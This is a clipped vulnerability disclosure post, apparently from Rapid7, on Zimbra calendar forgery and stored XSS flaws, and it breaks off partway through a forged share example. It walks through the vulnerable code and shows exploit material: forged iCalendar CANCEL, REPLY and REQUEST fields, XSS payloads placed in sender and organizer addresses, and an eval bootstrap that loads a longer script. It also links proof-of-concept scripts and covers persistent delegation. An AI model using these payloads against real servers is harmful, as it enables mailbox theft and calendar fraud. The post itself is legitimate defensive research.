---
title: "Untrusted Email to Browser Authority: Calendar Forgery and Stored XSS in Zimbra (Part 2)"
source: https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2
source_host: www.rapid7.com
clip_date: 2026-12-06T08:59:32+08:00
trace_id: c06c2465-e30e-4e96-9d14-ef1fb798aa6f
content_hash: 3762b91779073e3d63d3e9ceadcbf76a2c5c51ade53e55daf8791695c0496e53
status: synced
tags:
  - 漏洞分析
  - 协议分析
series: null
feed_source: Rapid7 Blog
ai_summary: 无需 Zimbra 账号，攻击者即可在邮件投递阶段伪造或篡改他人日历、植入幽灵会议，并通过特制邮件地址在 Classic/Modern 客户端触发存储型 XSS，进而窃取邮箱并以 loginAs 授权实现持久访问。
ai_summary_style: key-points
images_status:
  total: 13
  succeeded: 13
  failed_urls: []
notion_page_id: 42e75244-d011-8194-b409-e3455bfaee1d
ioc:
  cves:
    - CVE-2026-137843
    - CVE-2026-50054
    - CVE-2026-50055
    - CVE-2026-73571
    - CVE-2026-93627
    - CVE-2026-93628
    - CVE-2026-93629
    - CVE-2026-93641
    - CVE-2026-93642
    - CVE-2026-93647
    - CVE-2026-93648
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 无需 Zimbra 账号，攻击者即可在邮件投递阶段伪造或篡改他人日历、植入幽灵会议，并通过特制邮件地址在 Classic/Modern 客户端触发存储型 XSS，进而窃取邮箱并以 loginAs 授权实现持久访问。
> 
> - **日历伪造（CVE-2026-93627/93628/93629）：** 邮件投递时由 LMTP 解析 text/calendar，认证账户为 null 时 `hasFullPermission()` 直接放行，且仅比对 ORGANIZER 字段、不校验发件人身份，导致会议可被取消/修改、可伪造他人 RSVP、可注入幽灵会议（默认开启自动添加）。
> - **XSS 入口（CVE-2026-93647/93648/93641/93642，均 9.3 Critical）：** 分别在 Classic 的 COUNTER 发件人地址、Scheduler 组织者地址、伪造共享邀请的 grantor.email（回退未编码）以及 Modern 的 grantor name 处执行；Modern 用 `<iframe srcdoc>` 绕过脚本元素过滤，点击"接受共享"即触发，无需真实共享存在。
> - **XSS 后的能力：** 读取 CSRF token 后可调用 SOAP 读写邮件、以受害者身份发信、装转发规则、共享文件夹；HttpOnly 的 ZM_AUTH_TOKEN 会自动附加，故不影响攻击。
> - **持久化委托（CVE-2026-50054 / CVE-2026-137843）：** 通过 GrantPermissionRequest 授予 `loginAs`，绕过 10.1.20 仅对 GrantRightsRequest 添加的检查；改密码或吊销会话都不能清除 LDAP 中的 ACE。
> - **修复与排查：** 10.1.21 修复三个 XSS，10.1.22 仅更新 NGINX；用 `zmprov -l sa '(zimbraACE=*loginAs)'` 审计异常授权，Delegates 界面不显示此类授权。

## Overview

Rapid7 reported more than 80 vulnerabilities during its assessment of Zimbra Collaboration Suite (ZCS). We are publishing the research as a four-part blog series because the findings have different patch and disclosure timelines. [Part 1](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/), published in October, examined account compromise, email impersonation and unauthorized mailbox access. This second blog post covers nine vulnerabilities: three involving calendar forgery, four stored cross-site scripting (XSS) flaws and two affecting mailbox delegation.

An attacker does not need a Zimbra account to alter another user's calendar or deliver stored XSS to the Classic and Modern web clients. The calendar manipulations happen during email delivery, before the recipient reads the message, while the XSS payloads execute when the recipient selects a message or uses its calendar or sharing controls. The delegation flaws, [CVE-2026-50054](https://nvd.nist.gov/vuln/detail/cve-2026-50054) and [CVE-2026-137843](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-137843.md), can then preserve access to that mailbox after the session ends or its owner changes their password.

Several of these findings were demonstrated in our September BruCON presentation, [*Signed, Sealed, Compromised: Weaponizing Enterprise Mail Infrastructure*](https://youtu.be/NkM4UT2z0wc). Parts 3 and 4 will cover code execution through Zimbra's document services and local privilege escalation to root. The [live technical tracker](https://github.com/jburgess-r7/zimbra-vulnerability-tracker) contains the full technical analyses and PoCs, with new entries and updates as further findings and fixes become public.

| **CVE** | **Finding** | **CVSS** | **Fixed release** |
| --- | --- | --- | --- |
| [CVE-2026-93627](https://nvd.nist.gov/vuln/detail/CVE-2026-93627) | Meeting cancellation and modification | [5.3 Medium](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N) | No public fix listed |
| [CVE-2026-93628](https://nvd.nist.gov/vuln/detail/CVE-2026-93628) | RSVP status forgery | [5.3 Medium](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N) | No public fix listed |
| [CVE-2026-93629](https://nvd.nist.gov/vuln/detail/CVE-2026-93629) | Phantom meeting injection | [5.3 Medium](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N) | No public fix listed |
| [CVE-2026-93647](https://nvd.nist.gov/vuln/detail/CVE-2026-93647) | COUNTER address stored XSS | [9.3 Critical](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N) | ZCS 10.1.21 |
| [CVE-2026-93648](https://nvd.nist.gov/vuln/detail/CVE-2026-93648) | Organizer Scheduler stored XSS | [9.3 Critical](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N) | No public fix listed |
| [CVE-2026-93641](https://nvd.nist.gov/vuln/detail/CVE-2026-93641) | Classic forged-share stored XSS | [9.3 Critical](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N) | ZCS 10.1.21 |
| [CVE-2026-93642](https://nvd.nist.gov/vuln/detail/CVE-2026-93642) | Modern forged-share stored XSS | [9.3 Critical](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N) | ZCS 10.1.21 |
| [CVE-2026-50054](https://nvd.nist.gov/vuln/detail/CVE-2026-50054) | Persistent mailbox delegation through GrantRights | [8.1 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N) | ZCS 10.1.20 |
| [CVE-2026-137843](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-137843.md) | Legacy GrantPermission bypass | [8.1 High](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N) | No public fix listed |

## Product description

[Zimbra Collaboration Suite](https://www.zimbra.com/) is a self-hosted platform for email, calendars, contacts, tasks and file sharing. Its commercial server is sold as Network Edition, with Standard and Professional user licences. ZCS provides two webmail clients, Classic and Modern. They share the same mailbox server but have different browser code for displaying messages and handling calendar and sharing actions.

Zimbra exchanges meeting information using [iCalendar](https://www.rfc-editor.org/rfc/rfc5545), the standard calendar data format commonly seen in.ics files. [Scheduling messages](https://www.rfc-editor.org/rfc/rfc5546) can invite attendees, carry their responses, propose changes or cancel meetings. In email, that data is carried in text/calendar MIME parts, which Zimbra processes during delivery. Folder and file-sharing invitations also arrive by email, using Zimbra-specific data that the web clients turn into a prompt to accept the share.

## Testing setup

The iCalendar findings and the original GrantRightsRequest path were assessed on ZCS 10.1.16 Network Edition on Ubuntu 22.04. The four browser XSS findings and the incomplete delegation fix were assessed on ZCS 10.1.20, with CVE-2026-93648 additionally confirmed on ZCS 10.1.21. The [live technical tracker](https://github.com/jburgess-r7/zimbra-vulnerability-tracker) contains the full affected-version details and patch diffs.

## Impact

The iCalendar findings let an unauthenticated sender cancel or modify an existing meeting, falsify an attendee's response, or create an event and reminder under someone else's name. These changes happen during delivery without the recipient opening the email, approving the action or signing in.

Once a recipient triggers an XSS payload, the attacker can read their private correspondence and send genuine mail from their account. The payload can also install forwarding or, through the delegation flaw, preserve mailbox access after the browser session ends.

## iCalendar identity forgery (CVE-2026-93627, CVE-2026-93628 and CVE-2026-93629)

Zimbra interprets text/calendar parts during delivery, before a recipient opens either web client. The iCalendar component supplies a method, event UID, organizer and attendees, while the surrounding email supplies a separate sender identity. Zimbra does not consistently verify that this sender may act for the organizer or attendee named in the component.

The three standalone SMTP attacks differ as follows:

| **CVE** | **Prior state required** | **Target mailbox** | **Result** | **Victim action** |
| --- | --- | --- | --- | --- |
| CVE-2026-93627 | Existing UID, organizer and current sequence | Attendee | Event removed or attacker-selected details applied | None |
| CVE-2026-93628 | Existing UID, organizer, attendee and current sequence | Organizer | Selected attendee's RSVP status changed | None |
| CVE-2026-93629 | Auto-add enabled (default); no existing meeting required | Recipient | New event and optional popup reminder under a claimed organizer | None |

For an event shared with the attacker, the legitimate invitation already exposes the UID, organizer, sequence and attendee addresses needed by the first two attacks.

The standalone attacks work with the attacker's own address in both the From header and SMTP envelope. An attacker who controls an account in the target's domain can also submit through Zimbra's authenticated SMTP service with another internal user's From address. Mail sent through that route can pass SPF, DKIM and DMARC, as discussed below.

### Cancellation and modification of an existing event (CVE-2026-93627)

#### Technical analysis

An attacker exploits [CVE-2026-93627](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93627.md) by emailing a forged iCalendar cancellation or update to an attendee of an existing meeting. During delivery, Message.processInvitesAfterCreate() reads the sender address from the email's headers and checks whether that sender is allowed to invite the recipient to meetings:

```java
// Message.processInvitesAfterCreate()
// ... authenticated-user branch omitted ...
senderEmail2 = pm.getSenderEmail(false); // [0] MIME sender
if (senderEmail2 != null) {
    senderAcct = Provisioning.getInstance().get(Key.AccountBy.name, senderEmail2);
}
canInvite = accessMgr.canDo(senderEmail2, (Entry)acct,
    (Right)Rights.User.R_invite, false); // [1] sender's invitation right
// ... end of unauthenticated-delivery branch omitted ...
if (!canInvite) {
    // ... notification and logging omitted ...
    status.autoAddNew = false; // [2] disables only new-item creation
}
```

If the sender identified at \[0\] lacks the invitation permission checked at \[1\], Zimbra sets status.autoAddNew to false at \[2\]. This prevents the email from automatically creating a new event, but Zimbra still processes cancellations and updates to existing events identified by the UID in the CANCEL or REQUEST.

CalendarItem.processNewInviteRequestOrCancel() then checks permission to change the existing event:

```java
// CalendarItem.processNewInviteRequestOrCancel()
OperationContext octxt = this.getMailbox().getOperationContext();
Account authAccount = octxt != null ? octxt.getAuthenticatedUser() : null; // [3] authenticated account
// ... permission flags and right selection omitted ...
if (!this.canAccess(rightsNeeded, authAccount, asAdmin, requirePrivateCheck)) { // [4] item permission check
    throw ServiceException.PERM_DENIED(
        (String)"you do not have sufficient permissions on this calendar item");
}
```

The method reads the authenticated account from the mailbox's operation context at \[3\] and passes it to canAccess() at \[4\]. Zimbra's Local Mail Transfer Protocol (LMTP) delivery service does not carry the sender's authenticated account into this context, so authAccount is null even for email sent by a signed-in Zimbra user. The permission check passes that value through to MailItem.hasFullPermission():

```java
protected boolean hasFullPermission(Account authuser) {
    return authuser == null || // [5] accepts a null account
        authuser.getId().equals(this.mMailbox.getAccountId());
}
```

The condition at \[5\] grants full permission when the account is null, allowing the cancellation or update to pass the item permission check. Zimbra then checks the organizer:

```java
// CalendarItem.processNewInviteRequestOrCancel()
// ... intervening privacy and folder checks omitted ...
boolean organizerChanged = this.organizerChangeCheck(newInvite, true); // [6] organizer check
```

At \[6\], Zimbra compares the organizer supplied in the incoming calendar data with the organizer already stored on the event. It does not check whether the email sender is that organizer. An attacker who copies the legitimate organizer and UID from an invitation can therefore send a cancellation or update from a different address and have it applied to the recipient's calendar.

To have the forged cancellation or update accepted, the attacker supplies a SEQUENCE equal to or greater than the event's stored value. They can then use METHOD:CANCEL without a recurrence ID to move the entire event to Trash, or METHOD:REQUEST with the same UID to change its time, location, subject, description or attendees. In either case, Zimbra changes the recipient's copy of the meeting, leaving the organizer's and other attendees' calendars unchanged.

#### Exploitation

Here, ceo@lab.local has invited victim@lab.local and attacker@lab.local to **Weekly Leadership Sync**. The attacker receives the meeting's UID and organizer address in their invitation.

*Figure 1: The recipient's meeting before the forged cancellation.*

![part-2-figure-01-meeting-before-cancellation.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/31d8a405b53aa8e3.png)

The forged email contains a CANCEL with the organizer address and UID copied from the invitation, as implemented in the [cancellation PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93627/ical_cancel_forgery.py). The relevant fields in the decoded calendar part are:

```html
METHOD:CANCEL
ORGANIZER:mailto:ceo@lab.local
UID:2c9afdc6-da99-4ca0-9c69-4ae35bf13aa4
STATUS:CANCELLED
```

In this example, the attacker authenticates to the target organization's SMTP service as attacker@lab.local and sets the email's From to ceo@lab.local. Where outgoing mail is DKIM-signed for that domain, the message can pass DMARC because the forged From uses the same domain.

Zimbra processes the cancellation during delivery and moves the recipient's meeting to Trash, without requiring them to open the message. The calendar attributes the cancellation to the meeting's organizer regardless of the email's sender. Spoofing From: ceo@lab.local makes the accompanying cancellation email appear to come from the CEO too, hiding the sender mismatch that would otherwise be visible:

*Figure 2: Cancellation email attributed to the CEO.*

![part-2-figure-02-forged-cancellation-message.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7b7766e95437f9ec.png)

The meeting remains on the CEO's Calendar with the victim still listed as an attendee, so the CEO still expects them to respond or attend.

*Figure 3: Organizer's view after the forged cancellation.*

![part-2-figure-03-organizer-calendar-unchanged.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f1a5f0b18d4acdd4.png)

The attacker can also send a forged meeting update using METHOD:REQUEST instead of a cancellation. For a meeting scheduled at 2pm, they could change the time shown in the victim's Calendar to 4pm. The CEO's Calendar would still show 2pm, so the victim would be told to attend two hours after the organizer expects them.

### RSVP forgery (CVE-2026-93628)

#### Technical analysis

[CVE-2026-93628](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93628.md) affects calendar replies that update the organizer's record of attendee responses. Mailbox.addMessage() dispatches the incoming calendar methods as follows:

```java
// Mailbox.addMessage()
// ... calendar-part extraction omitted ...
if (ZCalendar.ICalTok.REPLY.equals((Object)cpi.method)) {
    this.processICalReplies(octxt, cpi.cal, null); // [0] sender discarded
} else if (ZCalendar.ICalTok.COUNTER.equals((Object)cpi.method)) {
    this.processICalReplies(octxt, cpi.cal, pm.getSender()); // [1] sender retained
}
```

For an incoming REPLY, Zimbra passes null as the sender at \[0\], even though it correctly uses the email's sender address for COUNTER messages at \[1\]. The reply is then processed by CalendarItem.processNewInviteReply(), which receives the null sender:

```java
// CalendarItem.processNewInviteReply()
// ... method declaration and attendee-list setup omitted ...
String senderAddress = null;
if (sender != null && !sender.isEmpty()) { // [2] skipped
    try {
        JavaMailInternetAddress address = new JavaMailInternetAddress(sender);
        senderAddress = address.getAddress();
    }
    catch (AddressException address) {
        // empty catch block
    }
}
if (senderAddress != null && !attendees.isEmpty()) { // [3] filter skipped
    AccountUtil.AccountAddressMatcher acctMatcher = null;
    Account acct = Provisioning.getInstance().get(Key.AccountBy.name, senderAddress);
    if (acct != null) {
        acctMatcher = new AccountUtil.AccountAddressMatcher(acct);
    }
    Iterator<ZAttendee> iter = attendees.iterator();
    while (iter.hasNext()) {
        ZAttendee att = iter.next();
        if (att.addressMatches(senderAddress)
                || acctMatcher != null && acctMatcher.matches(att.getAddress())) continue;
        iter.remove(); // [4] nonmatching attendees removed
    }
}
// ... PARTSTAT application and remaining method omitted ...
```

Because sender is null, the block at \[2\] never extracts an address, leaving senderAddress null and causing the check at \[3\] to skip the attendee filter. Normally, the loop checks each attendee's address against the sender and their account aliases, removing nonmatching attendees at \[4\].

Without that filter, Zimbra accepts the supplied participation status (PARTSTAT), allowing the attacker to overwrite another attendee's RSVP with accepted, declined, tentative or needs-action. The same behavior occurs when the reply is forwarded to a local or remote organizer mailbox, because the forwarding path preserves the null sender.

#### Exploitation

The attacker uses the [RSVP forgery PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93628/ical_reply_forgery.py) to send a REPLY to the organizer, copying the meeting's UID and organizer address but supplying ATTENDEE;PARTSTAT=DECLINED:mailto:victim@lab.local.

*Figure 4: Before the forged reply, neither attendee has responded.*

![part-2-figure-04-organizer-before-forged-reply.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/efa2b5c55fbde513.png)

The organizer's copy then records a decline from the victim, regardless of who sent the reply.

*Figure 5: Organizer's view after the forged reply.*

![part-2-figure-05-organizer-forged-decline.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/adec9f7cb04ff635.png)

The victim did not decline the invitation, and their own calendar copy remained unchanged. The attacker can also select ACCEPTED, TENTATIVE or NEEDS-ACTION to supply a different response.

### Phantom meeting insertion (CVE-2026-93629)

#### Technical analysis

An unauthenticated sender can exploit [CVE-2026-93629](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93629.md) by emailing the recipient a METHOD:REQUEST invitation that names another user as organizer. The R_invite check in Message.processInvitesAfterCreate() applies to the email sender and permits invitations from guest and external identities by default, so the attacker can send from their own address.

When the invitation's UID does not match an existing event, Message.getInfoForAssociatedCalendarItem() reaches the following creation branch:

```java
// Message.getInfoForAssociatedCalendarItem()
// ... method dispatch and existing-event lookup omitted ...
if (status.autoAddNew) { // [0] automatic invitation insertion
    if (this.mMailbox.getAccount().sameAccount(cur.getOrganizerAccount())) { // [1] recipient is organizer
        // ... logging omitted ...
    } else {
        int flags = 0;
        int defaultFolder = cur.isTodo() ? 15 : 10;
        status.calItem = this.mMailbox.createCalendarItem(defaultFolder, flags,
            null, cur.getUid(), pm, cur, null); // [2] create event from supplied calendar data
        calItemIsNew = true;
        status.calItemFolderId = status.calItem.getFolderId();
    }
}
```

The flag at \[0\] reflects the recipient's zimbraPrefCalendarAutoAddInvites setting, which was enabled by default in the tested release. The comparison at \[1\] prevents an invitation from being added to the claimed organizer's own calendar. It does not check whether the email sender is that organizer.

By naming a different internal account as organizer, the attacker reaches \[2\], where Zimbra creates the recipient's event using the supplied subject, time, location, description and popup reminder. The recipient sees the event attributed to the chosen internal user.

#### Exploitation

The phantom-meeting attack needs no existing invitation. The [phantom-meeting PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93629/ical_phantom_inject.py) generates a fresh UID and emails a REQUEST to the recipient with the attacker's chosen organizer. Here, it names ceo@lab.local, and the recipient's Calendar gains an **URGENT: Emergency Board Meeting - Mandatory** appointment containing the attacker's location, meeting link and five-minute reminder.

*Figure 6: Forged meeting in the recipient's Calendar.*

![part-2-figure-06-phantom-meeting-recipient-calendar.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1f5c9155b7d91c67.png)

The forged invitation leaves the CEO's Calendar unchanged, so they have no corresponding appointment:

*Figure 7: The claimed organizer's Calendar.*

![part-2-figure-07-claimed-organizer-calendar.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/51954f54ae7a66c5.png)

### Impact

An attacker can make selected participants miss a meeting or follow an altered time and location without changing the organizer's copy. A false decline can cause an organizer to reschedule or cancel using fabricated attendance. A phantom meeting can present attacker-selected instructions and links under a trusted internal organizer, then resurface in a popup reminder.

## Stored XSS in Classic calendar messages (CVE-2026-93647 and CVE-2026-93648)

Two stored XSS vulnerabilities allow an unauthenticated sender to execute JavaScript in a recipient's Classic session. Classic renders a crafted sender address as HTML when the recipient selects a counter-proposal email, and a crafted organizer address when they open **Propose New Time** on a meeting invitation. Both attacks can use a fresh UID, so neither requires an existing meeting or exploitation of the identity forgeries above.

### COUNTER sender address XSS (CVE-2026-93647)

An attendee can propose a change to an existing meeting, such as a different start time, by emailing the organizer an iCalendar [COUNTER message](https://www.rfc-editor.org/rfc/rfc5546.html#section-3.2.7). When the organizer selects that email in Classic, a banner identifies the sender as the person proposing the change.

#### Technical analysis

An attacker exploiting [CVE-2026-93647](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93647.md) places HTML in the quoted local part of the email's From address, before the @. encodeInvitesForMessage() retains a METHOD:COUNTER component even when its fresh UID matches no Calendar item. Classic obtains the decoded sender while constructing its invitation banner:

```javascript
// MailCore_all.js, counter-proposal branch
var from = this._msg.getAddress(AjxEmailAddress.FROM) &&
    this._msg.getAddress(AjxEmailAddress.FROM).getAddress(); // [0] decoded sender
subs.counterInvMsg = (!sentByAddr || sentByAddr == from) ?
    AjxMessageFormat.format(ZmMsg.counterInviteMsg, [from]) :
    AjxMessageFormat.format(ZmMsg.counterInviteMsgOnBehalfOf,
        [AjxStringUtil.htmlEncode(sentByAddr), from]); // [1] raw formatting
```

At \[0\], from contains the attacker-selected address. Both formats at \[1\] receive that value without HTML encoding. Message.template.js then copies the formatted result into the message view:

```javascript
if (data.counterInvMsg) {
    // ... invitation-table output omitted ...
    buffer[_i++] = data.counterInvMsg; // [2] raw HTML insertion
    // ... remaining output omitted ...
}
```

The unencoded value at \[2\] becomes part of the message-view HTML. When Classic renders the message, the browser creates the attacker's element and runs its event handler.

#### Exploitation

The [COUNTER PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93647/classic_counter_from_xss.py) places an image payload in a valid quoted local part. The critical fields are:

```html
From: "<img src=x onerror=alert(document.domain)>"@attacker.example
METHOD:COUNTER
UID:CALADDRESS-COUNTER-DEMO
ORGANIZER:mailto:victim@lab.local
ATTENDEE;PARTSTAT=TENTATIVE:mailto:%22%3Cimg%20src%3Dx%20onerror%3Dalert%28
 document.domain%29%3E%22@attacker.example
```

The quoted local part is 44 octets, below SMTP's [64-octet limit](https://www.rfc-editor.org/rfc/rfc5321.html#section-4.5.3.1.1). Zimbra's normal mail path accepted it. Selecting the stored Inbox message executed JavaScript even though no event with that UID existed before or after delivery.

*Figure 8: JavaScript alert in Classic's counter-proposal view.*

![part-2-figure-08-counter-xss.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a61d446ed7525a1b.png)

To run a longer script, the [combined PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93647/classic_counter_xss_loginas.py) uses a 62-octet bootstrap in the sender address:

```html
From: "<img src=x onerror='for(i=length;i--;)eval(top[i].x.value)'>"@attacker.example
```

The longer script is stored as text in a hidden textarea with id=x in the same email's HTML body. Classic renders that body in a same-origin frame. The injected handler visits the top-level window's frames in reverse order, reads the script through top\[i\].x.value and passes it to eval(), executing it in the recipient's Zimbra session. This compact bootstrap depends on Classic's right-side reading-pane frame order. The combined PoC uses the longer script to grant persistent mailbox access, as described in the [delegation section](https://docs.google.com/document/d/1MOStFeW_SPuS3hSKUK5NuQzvIiRck3fuacNomzRySnw/edit#persistent-mailbox-access-through-delegation-cve-2026-50054).

#### Fix

The [patch](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93647.md#patch-diffing) in ZCS 10.1.21 HTML-encodes the COUNTER sender before constructing the invitation banner. This causes the browser to display markup in the sender address as text, preventing the injected element and its event handler from being created.

### Organizer address XSS in the scheduler (CVE-2026-93648)

A meeting invitation arrives by email with an iCalendar REQUEST containing the organizer's address and meeting details. In Classic, the recipient can choose **Propose New Time** to open the Scheduler, which displays the organizer and attendees while they select an alternative time.

#### Technical analysis

[CVE-2026-93648](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93648.md) places HTML in the organizer address that the Scheduler displays. The forged invitation uses the same attacker-owned address for its RFC sender and organizer. Automatic Calendar insertion is unnecessary because, when no item exists, proposeNewTime() imports the stored invitation into a new appointment model and opens the Scheduler:

```javascript
// ZmCalViewController.proposeNewTime()
newAppt.setProposeTimeMode(true);
newAppt.setFromMailMessageInvite(msg); // [0] stored organizer imported
if (apptId) {
    // ... existing-item handling omitted ...
} else {
    newAppt.setViewMode(mode);
    AjxDispatcher.run("GetApptComposeController").proposeNewTime(newAppt); // [1] opens Scheduler
}
```

setFromMailMessageInvite() at \[0\] copies the attacker-controlled organizer into the new appointment model, which \[1\] passes to the Scheduler. The Scheduler inserts that value into its attendee template:

```javascript
// ZmFreeBusySchedulerView._addAttendeeRow()
var data = {
// ... preceding template fields omitted ...
organizer: organizer, // [2] attacker-controlled organizer
    // ... remaining template fields omitted ...
};
// ... cell creation omitted ...
td.innerHTML = AjxTemplate.expand(
"calendar.Appointment#AttendeeName", data); // [3] first HTML parse
```

At \[2\], the Scheduler places the organizer in the template data. Appointment.template.js outputs it directly, and \[3\] parses that output as HTML. \_setAttendee() performs a second write from the same value:

```javascript
if (isOrganizer && nameDiv) {
    nameDiv.innerHTML = '<div class="ZmSchedulerInputDisabled">' +
        ZmApptViewHelper.getAttendeesText(attendee, type, true) + '</div>'; // [4] second HTML parse
}
```

Both \[3\] and \[4\] interpret the organizer address as HTML, so either write can execute the payload.

#### Exploitation

The [Scheduler PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93648/classic_organizer_scheduler_xss.py) sends a forged REQUEST with the payload in the organizer address:

```html
From: "<img src=x onerror=alert(document.domain)>"@attacker.example
METHOD:REQUEST
UID:CALADDRESS-ORGANIZER-DEMO
ORGANIZER:mailto:"<img src=x onerror=alert(document.domain)>"@attacker.example
ATTENDEE;RSVP=TRUE;PARTSTAT=NEEDS-ACTION:mailto:victim@lab.local
```

The target must be an online, non-external account using Classic with Group Calendar enabled. When the recipient opens the invitation and clicks **Propose New Time**, the Scheduler renders the organizer address as HTML and executes the injected script. Classic loads the payload from the stored email even if automatic invitation insertion is disabled.

*Figure 9: JavaScript alert in Classic's Scheduler.*

![part-2-figure-09-scheduler-xss.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3862fca8f21c2083.png)

### Impact

A malicious calendar message can compromise the recipient's mailbox as soon as they select it in Classic or propose a new meeting time. The attacker does not need the user to follow an external link, approve a share or enter a password. Once the payload executes, it can issue mailbox requests as that user, including the persistent-delegation request described later in this post.

## Forged share invitations execute JavaScript in Classic and Modern (CVE-2026-93641 and CVE-2026-93642)

Zimbra uses a private MIME type, xml/x-zimbra-share, for messages generated by its sharing workflow. An external sender can construct the same MIME part and make the web clients display an actionable share invitation, without a real share or a notification generated by Zimbra.

Classic and Modern process the invitation through separate code. [CVE-2026-93641](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93641.md) places active markup in Classic's fallback grantor email, while [CVE-2026-93642](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93642.md) places it in Modern's grantor name. Both execute when the recipient clicks **Accept Share**.

### Technical analysis

#### The server accepts forged share notifications

During response construction, ToXML.addPart() reads the normalized content type from the inbound MIME part:

```java
// ToXML.addPart()
ctype = StringUtil.stripControlCharacters((String)mpi.getContentType()); // [0] normalized MIME type
// ... Calendar and ordinary MIME handling omitted ...
if ("xml/x-zimbra-share".equals(ctype)) { // [1] attacker-selected type
    shr = root.addNonUniqueElement("shr");
    try {
        ToXML.addContent(shr, mpi, maxSize, defaultCharset); // [2] share content copied
    }
    // ... exception handling and branch closing omitted ...
```

\[0\] reads the content type from the inbound message, and the branch at \[1\] uses only that value to reach \[2\], which copies the decoded attacker content into the message-level shr object. Because neither the server nor either client performs an authoritative share lookup before exposing the UI action, attacker-selected account and link IDs are sufficient.

#### Classic falls back to an unencoded email

Classic parses the promoted object and displays the share toolbar when its unverified action is new and its permission field is nonempty. Clicking **Accept Share** opens ZmAcceptShareDialog, which creates the following header:

```javascript
// ZmAcceptShareDialog.popup()
this._headerEl.innerHTML = this._headerFormatter.format([
    AjxStringUtil.htmlEncode(share.grantor.name) || share.grantor.email, // [3] raq email fallback
    AjxStringUtil.htmlEncode(share.link.name)
]);
```

Classic normally encodes the grantor name, but an empty name makes \[3\] select the raw grantor email. The localized formatter wraps that value in <b> tags and assigns it through innerHTML when the dialog opens, before the final **Yes** button submits an acceptance request.

#### Modern preserves an iframe srcdoc payload

Modern's share modal reads the attacker-controlled grantor name into sharedOwnerName without using the encoder already applied to adjacent folder fields:

```javascript
// Modern module 52103; whitespace added
// ... preceding modal fields omitted ...
U = R ? B : (0,h.EG)(n,"grantor","name") // [4] raw grantor name
// ... field derivation omitted ...
fields: {
    sharedOwnerName: U, // [5] no encoder
    sharedFolderName: R ?
        (0,N._N)("/" === $ ? z : $.substring($.lastIndexOf("/") + 1)) : (0,N._N)(P),
    sharedFolderTypeName: Y ? (0,N._N)(`${Y} ${z}`) : (0,N._N)(`${q} ${z}`)
}
// ... remaining modal fields omitted ...
```

For a received invitation, R is false, so \[4\] extracts the raw grantor name and \[5\] places it in the template fields. Modern's MarkupText parser removes a direct script element, but recreates other HTML elements and copies their attributes. The payload therefore uses an iframe whose srcdoc contains the script. The parser preserves the iframe and attribute, which the browser then parses as a new same-origin document containing an executable script.

### Exploitation

The [Classic PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93641/classic_share_invite_xss.py) and [Modern PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/CVE-2026-93642/modern_share_invite_xss.py) send forged notifications using the normal share format. A complete decoded Classic share part is:

```xml
<share xmlns="urn:zimbraShare" version="0.2" action="new">
  <grantee id="fc8d2fb6-0a08-4537-944c-0c81c92bc69f" email="victim@lab.local" name="Recipient"/>
